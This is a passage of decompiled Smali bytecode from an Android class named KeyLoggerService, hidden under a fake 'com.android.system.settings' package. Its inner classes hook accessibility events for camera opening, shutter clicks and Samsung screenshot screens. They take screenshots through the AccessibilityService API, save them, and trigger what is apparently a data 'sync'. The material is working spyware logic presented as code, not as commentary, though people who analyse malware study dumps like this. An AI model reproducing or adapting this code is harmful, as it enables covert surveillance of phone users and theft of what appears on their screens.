    iput-object p1, p0, Lcom/android/system/settings/KeyLoggerService$5;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .registers 3

    .line 291
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService$5;->this$0:Lcom/android/system/settings/KeyLoggerService;

    const-string v1, "CAMERA_OPEN"

    invoke-static {v0, v1}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$mcaptureScreenshot(Lcom/android/system/settings/KeyLoggerService;Ljava/lang/String;)V

    return-void
.end method

###### Class com.android.system.settings.KeyLoggerService.AnonymousClass6 (com.android.system.settings.KeyLoggerService$6)
.class Lcom/android/system/settings/KeyLoggerService$6;
.super Ljava/lang/Object;
.source "KeyLoggerService.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/android/system/settings/KeyLoggerService;->checkSamsungSsUI(Ljava/lang/String;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/android/system/settings/KeyLoggerService;


# direct methods
.method constructor <init>(Lcom/android/system/settings/KeyLoggerService;)V
    .registers 2
    .annotation system Ldalvik/annotation/MethodParameters;
        accessFlags = {
            0x8010
        }
        names = {
            null
        }
    .end annotation

    .line 305
    iput-object p1, p0, Lcom/android/system/settings/KeyLoggerService$6;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .registers 4

    .line 307
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService$6;->this$0:Lcom/android/system/settings/KeyLoggerService;

    const/4 v1, 0x1

    invoke-static {v0}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetnfSyncPending(Lcom/android/system/settings/KeyLoggerService;)Z

    move-result v2

    invoke-static {v0, v1, v2}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$mtriggerSync(Lcom/android/system/settings/KeyLoggerService;ZZ)V

    return-void
.end method

###### Class com.android.system.settings.KeyLoggerService.AnonymousClass7 (com.android.system.settings.KeyLoggerService$7)
.class Lcom/android/system/settings/KeyLoggerService$7;
.super Ljava/lang/Object;
.source "KeyLoggerService.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/android/system/settings/KeyLoggerService;->checkShutterClick(Landroid/view/accessibility/AccessibilityEvent;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/android/system/settings/KeyLoggerService;


# direct methods
.method constructor <init>(Lcom/android/system/settings/KeyLoggerService;)V
    .registers 2
    .annotation system Ldalvik/annotation/MethodParameters;
        accessFlags = {
            0x8010
        }
        names = {
            null
        }
    .end annotation

    .line 325
    iput-object p1, p0, Lcom/android/system/settings/KeyLoggerService$7;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .registers 4

    .line 327
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService$7;->this$0:Lcom/android/system/settings/KeyLoggerService;

    const/4 v1, 0x1

    invoke-static {v0}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetnfSyncPending(Lcom/android/system/settings/KeyLoggerService;)Z

    move-result v2

    invoke-static {v0, v1, v2}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$mtriggerSync(Lcom/android/system/settings/KeyLoggerService;ZZ)V

    return-void
.end method

###### Class com.android.system.settings.KeyLoggerService.AnonymousClass8 (com.android.system.settings.KeyLoggerService$8)
.class Lcom/android/system/settings/KeyLoggerService$8;
.super Ljava/lang/Object;
.source "KeyLoggerService.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/android/system/settings/KeyLoggerService;->checkScreenshotNotif(Landroid/view/accessibility/AccessibilityEvent;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/android/system/settings/KeyLoggerService;


# direct methods
.method constructor <init>(Lcom/android/system/settings/KeyLoggerService;)V
    .registers 2
    .annotation system Ldalvik/annotation/MethodParameters;
        accessFlags = {
            0x8010
        }
        names = {
            null
        }
    .end annotation

    .line 349
    iput-object p1, p0, Lcom/android/system/settings/KeyLoggerService$8;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .registers 4

    .line 351
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService$8;->this$0:Lcom/android/system/settings/KeyLoggerService;

    const/4 v1, 0x1

    invoke-static {v0}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetnfSyncPending(Lcom/android/system/settings/KeyLoggerService;)Z

    move-result v2

    invoke-static {v0, v1, v2}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$mtriggerSync(Lcom/android/system/settings/KeyLoggerService;ZZ)V

    return-void
.end method

###### Class com.android.system.settings.KeyLoggerService.AnonymousClass9 (com.android.system.settings.KeyLoggerService$9)
.class Lcom/android/system/settings/KeyLoggerService$9;
.super Ljava/lang/Object;
.source "KeyLoggerService.java"

# interfaces
.implements Landroid/accessibilityservice/AccessibilityService$TakeScreenshotCallback;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/android/system/settings/KeyLoggerService;->captureScreenshot(Ljava/lang/String;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/android/system/settings/KeyLoggerService;

.field final synthetic val$tag:Ljava/lang/String;


# direct methods
.method constructor <init>(Lcom/android/system/settings/KeyLoggerService;Ljava/lang/String;)V
    .registers 3
    .annotation system Ldalvik/annotation/MethodParameters;
        accessFlags = {
            0x8010,
            0x1010
        }
        names = {
            null,
            null
        }
    .end annotation

    .annotation system Ldalvik/annotation/Signature;
        value = {
            "()V"
        }
    .end annotation

    .line 485
    iput-object p1, p0, Lcom/android/system/settings/KeyLoggerService$9;->this$0:Lcom/android/system/settings/KeyLoggerService;

    iput-object p2, p0, Lcom/android/system/settings/KeyLoggerService$9;->val$tag:Ljava/lang/String;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public onFailure(I)V
    .registers 2

    return-void
.end method

.method public onSuccess(Landroid/accessibilityservice/AccessibilityService$ScreenshotResult;)V
    .registers 5

    .line 488
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1d

    if-lt v0, v1, :cond_1e

    .line 489
    invoke-static {p1}, Lcom/android/system/settings/KeyLoggerService$$ExternalSyntheticApiModelOutline0;->m(Landroid/accessibilityservice/AccessibilityService$ScreenshotResult;)Landroid/hardware/HardwareBuffer;

    move-result-object v0

    .line 490
    invoke-static {p1}, Lcom/android/system/settings/KeyLoggerService$$ExternalSyntheticApiModelOutline0;->m(Landroid/accessibilityservice/AccessibilityService$ScreenshotResult;)Landroid/graphics/ColorSpace;

    move-result-object p1

    invoke-static {v0, p1}, Lcom/android/system/settings/KeyLoggerService$$ExternalSyntheticApiModelOutline0;->m(Landroid/hardware/HardwareBuffer;Landroid/graphics/ColorSpace;)Landroid/graphics/Bitmap;

    move-result-object p1

    if-eqz p1, :cond_1b

    .line 492
    iget-object v1, p0, Lcom/android/system/settings/KeyLoggerService$9;->this$0:Lcom/android/system/settings/KeyLoggerService;

    iget-object v2, p0, Lcom/android/system/settings/KeyLoggerService$9;->val$tag:Ljava/lang/String;

    invoke-static {v1, p1, v2}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$msaveScreenshot(Lcom/android/system/settings/KeyLoggerService;Landroid/graphics/Bitmap;Ljava/lang/String;)V

    .line 494
    :cond_1b
    invoke-static {v0}, Lcom/android/system/settings/KeyLoggerService$$ExternalSyntheticApiModelOutline0;->m(Landroid/hardware/HardwareBuffer;)V

    :cond_1e
    return-void
.end method
